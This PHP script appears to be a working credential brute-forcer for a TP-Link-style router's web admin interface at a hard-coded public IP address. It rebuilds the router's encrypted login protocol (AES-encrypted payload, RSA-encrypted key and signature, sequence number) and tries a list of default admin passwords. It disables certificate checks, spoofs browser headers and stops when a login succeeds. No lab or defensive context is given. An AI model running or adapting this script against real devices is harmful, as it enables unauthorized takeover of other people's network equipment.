<?php
header('Content-Type: text/plain');
$PEM="-----BEGIN PUBLIC KEY-----\nMFwwDQYJKoZIhvcNAQEBBQADSwAwSAJBAOM1fxZOPb2gv3mJnH1t4105CQyYuW2E\nuEPB1q1AvnkUtVydK53TLLSemmdF2qZipTyWIoyCpKv1Xn1Ocn3HoxsCAwEAAQ==\n-----END PUBLIC KEY-----\n";
$b='https://210.247.205.18';
$ua='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36';
function q($u,$j,$ua,$m='GET',$d=null){
 $ch=curl_init($u);
 $h=array('Referer: https://210.247.205.18/','User-Agent: '.$ua);
 if($d!==null){$h[]='Content-Type: text/plain';}
 curl_setopt_array($ch,array(CURLOPT_RETURNTRANSFER=>1,CURLOPT_SSL_VERIFYPEER=>0,CURLOPT_SSL_VERIFYHOST=>0,CURLOPT_TIMEOUT=>15,CURLOPT_HTTPHEADER=>$h,CURLOPT_COOKIEJAR=>$j,CURLOPT_COOKIEFILE=>$j));
 if($d!==null){curl_setopt($ch,CURLOPT_POST,1);curl_setopt($ch,CURLOPT_POSTFIELDS,$d);}
 $r=curl_exec($ch);$c=curl_getinfo($ch,CURLINFO_HTTP_CODE);$e=curl_error($ch);curl_close($ch);
 return array($c,$r,$e);
}
$pairs=array(array('admin','password'),array('admin','12345678'),array('admin','123456789'),array('admin','tplink'),array('admin','admin123'),array('admin','Admin1234#'));
foreach($pairs as $pp){
 $u=$pp[0];$p=$pp[1];
 $j=tempnam(sys_get_temp_dir(),'i');
 list($c,$parm,$e)=q($b.'/cgi/getParm',$j,$ua);
 preg_match('/seq="(\d+)"/',$parm,$m); $seq=intval($m[1]);
 $k='';$v='';for($i=0;$i<16;$i++){$k.=mt_rand(0,9);$v.=mt_rand(0,9);}
 $h=md5($u.$p);
 $at="username=$u\r\npassword=$p\r\n";
 $cnt=substr_count($at,"\r\n");
 $pl="8=/cgi/login\r\n[/cgi/login#0,0,0,0,0,0#0,0,0,0,0,0]0,$cnt\r\n".$at;
 $ct=openssl_encrypt($pl,'aes-128-cbc',$k,OPENSSL_RAW_DATA,$v);
 $b64=base64_encode($ct);
 $sp="key=$k&iv=$v&h=$h&s=".($seq+strlen($b64));
 $enc='';$ok=1;
 foreach(str_split($sp,53) as $ch){$o='';if(!openssl_public_encrypt($ch,$o,$PEM,OPENSSL_PKCS1_PADDING)){$ok=0;break;}$enc.=bin2hex($o);}
 if(!$ok){echo "RSAFAIL\n";exit;}
 $body="sign=$enc\r\ndata=$b64\r\n";
 list($c2,$r2,$e2)=q($b.'/cgi_gdpr?8=/cgi/login',$j,$ua,'POST',$body);
 $out=$r2;
 if($r2!=='' && preg_match('#^[A-Za-z0-9+/=]+$#',$r2) && strlen($r2)%4==0){
   $d=openssl_decrypt(base64_decode($r2),'aes-128-cbc',$k,OPENSSL_RAW_DATA,$v);
   if($d!==false){$out='DEC['.$d.']';}
 }
 list($c3,$info,$e3)=q($b.'/cgi/info',$j,$ua);
 preg_match('/userType="([^"]*)"/',$info,$mt); preg_match('/bSecured=(\d)/',$info,$ms);
 $ut=isset($mt[1])?$mt[1]:'?'; $bs=isset($ms[1])?$ms[1]:'?';
 echo "TRY $u/$p => code=$c2 resp=$out | userType=$ut bSecured=$bs\n";
 @unlink($j);
 if($bs==='0'){echo "SUCCESS $u/$p\n";break;}
 sleep(1);
}
